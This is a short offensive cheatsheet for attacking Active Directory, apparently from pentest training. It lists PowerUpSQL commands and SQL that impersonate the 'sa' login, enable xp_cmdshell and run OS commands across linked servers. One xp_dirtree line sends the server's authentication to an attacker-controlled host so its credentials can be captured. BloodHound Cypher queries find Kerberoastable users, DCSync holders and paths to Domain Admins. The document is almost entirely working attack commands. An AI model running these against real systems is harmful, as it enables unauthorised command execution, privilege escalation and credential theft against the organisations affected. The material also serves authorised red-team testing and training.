# PowerUpSQL & BloodHound Cypher Cheatsheet

---

## PowerUpSQL Quick Reference

```powershell
. C:\AD\Tools\PowerUpSQL.ps1

Get-SQLInstanceDomain                                        # Find SQL SPNs in AD
Get-SQLConnectionTest -Instance <SQL_INSTANCE>               # Test auth
Get-SQLServerLink -Instance <SQL_INSTANCE>                   # Direct linked servers
Get-SQLServerLinkCrawl -Instance <SQL_INSTANCE>              # Crawl nested links
Invoke-SQLOSCmd -Instance <SQL_INSTANCE> -Command "whoami" -RawResults
```

```sql
SELECT SUSER_SNAME();
SELECT IS_SRVROLEMEMBER('sysadmin');
EXEC sp_linkedservers;
SELECT * FROM sys.servers;
EXECUTE AS LOGIN = 'sa';
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
EXEC ('xp_cmdshell ''whoami'';') AT [LINKED_SERVER];
EXEC master..xp_dirtree '\\<ATTACKER_IP>\share';
```

---

## BloodHound Cypher Queries

```cypher
// All Kerberoastable users
MATCH (u:User {hasspn:true}) RETURN u

// All AS-REP Roastable users
MATCH (u:User {dontreqpreauth:true}) RETURN u

// Shortest path from owned principals to Domain Admins
MATCH (n {owned:true}), (m:Group {name:'DOMAIN ADMINS@<DOMAIN>'}), p=shortestPath((n)-[*1..]->(m)) RETURN p

// Computers with Unconstrained Delegation (excluding DCs)
MATCH (c:Computer {unconstraineddelegation:true}) WHERE NOT c.name CONTAINS 'DC' RETURN c

// Principals with DCSync rights
MATCH p=(n)-[:MemberOf|GetChanges|GetChangesAll*1..]->(d:Domain) RETURN p

// All Users with Local Admin rights on more than 1 computer
MATCH (u:User)-[:AdminTo]->(c:Computer) WITH u, count(c) AS cnt WHERE cnt > 1 RETURN u.name, cnt ORDER BY cnt DESC
```

